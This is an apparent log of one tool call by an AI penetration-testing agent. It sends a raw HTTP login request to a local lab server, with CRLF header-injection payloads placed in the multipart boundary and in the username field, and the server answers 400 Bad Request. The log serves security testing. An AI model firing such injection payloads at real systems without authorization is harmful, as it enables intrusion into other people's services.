# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4-3
- **Call ID**: 3JFpyXLQsbtssqFQMQnIswhYmIF

## Parameters

Parameter generation took **19.11s**

### Raw AI Response

``````````
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "params": {
    "https": "auto",
    "timeout": 10,
    "redirect-times": 0,
    "show-request": "yes",
    "keyword": "X-Boundary-HRS"
  }
}

<|TOOL_PARAM_packet_fb1ca|>
POST /login HTTP/1.1
Host: 127.0.0.1:32852
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary%0d%0aX-Boundary-HRS: proof
Content-Length: 340
Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0

------WebKitFormBoundary%0d%0aX-Boundary-HRS: proof
Content-Disposition: form-data; name="username"

test%0d%0aX-Body-HRS: proof
------WebKitFormBoundary%0d%0aX-Boundary-HRS: proof
Content-Disposition: form-data; name="password"

test
------WebKitFormBoundary%0d%0aX-Boundary-HRS: proof--

<|TOOL_PARAM_packet_END_fb1ca|>
``````````

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: X-Boundary-HRS
method: GET
packet: |
    POST /login HTTP/1.1
    Host: 127.0.0.1:32852
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
    Content-Type: multipart/form-data; boundary=----WebKitFormBoundary%0d%0aX-Boundary-HRS: proof
    Content-Length: 340
    Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0

    ------WebKitFormBoundary%0d%0aX-Boundary-HRS: proof
    Content-Disposition: form-data; name="username"

    test%0d%0aX-Body-HRS: proof
    ------WebKitFormBoundary%0d%0aX-Boundary-HRS: proof
    Content-Disposition: form-data; name="password"

    test
    ------WebKitFormBoundary%0d%0aX-Boundary-HRS: proof--
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32852/login (https=false)
[info] request packet (596 bytes):
POST /login HTTP/1.1
Host: 127.0.0.1:32852
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary%0d%0aX-Boundary-HRS: proof
Content-Length: 298
Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0

------WebKitFormBoundary%0d%0aX-Boundary-HRS: proof
Content-Disposition: form-data; name="username"

test%0d%0aX-Body-HRS: proof
------WebKitFormBoundary%0d%0aX-Boundary-HRS: proof
Content-Disposition: form-data; name="password"

test
------WebKitFormBoundary%0d%0aX-Boundary-HRS: proof--

[info] remote 127.0.0.1:32852 is open
[info] dns: 163ns, connect: 175.909µs, server: 55.655017ms, total: 56.550718ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 167)
[info] request packet [size:596] saved to /home/djx/yakit-projects/temp/http-request-3706873912.txt
[info] response packet [size:525] saved to /home/djx/yakit-projects/temp/http-response-3250213693.txt
[info] response packet (525 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 02:35:48 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Set-Cookie: session=lv2tLZYJAhjS7KNYPyNRzgZaBiF5AT0Hq0zEfSYZoF0; Expires=Wed, 14 Oct 2026 02:35:48 GMT; HttpOnly; Path=/
Content-Type: text/html; charset=utf-8
Content-Length: 167

<!doctype html>
<html lang=en>
<title>400 Bad Request</title>
<h1>Bad Request</h1>
<p>The browser (or proxy) sent a request that this server could not understand.</p>

[info] searching keyword pattern: X-Boundary-HRS
``````````

## STDERR

(empty)
